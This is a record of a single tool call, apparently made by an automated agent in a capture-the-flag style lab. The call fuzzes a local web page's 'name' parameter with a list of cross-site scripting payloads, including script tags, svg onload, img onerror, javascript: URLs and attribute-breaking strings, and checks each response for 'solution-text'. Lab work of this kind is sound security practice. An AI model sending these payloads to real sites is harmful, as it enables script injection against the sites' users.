# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1200,"max-requests":30,"regexp-match":"solution-text.{0,140}","timeout":10,"url":"http://127.0.0.1:33082/page?name={{params(p)}}","variables":{"p":["\u003cscript\u003ealert('XSS')\u003c/script\u003e","\u003csvg/onload=alert('XSS')\u003e","\u003ciframe src=javascript:alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cimg src=1 onerror=alert('XSS')\u003e","javascript:alert('XSS')","\u003ca href=javascript:alert('XSS')\u003ex\u003c/a\u003e","eyJmbGFnIjoiWFNTIn0=","flag","","alert('XSS')","'\u003e","\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e"]}},"identifier":"probe_success_vectors"}
```

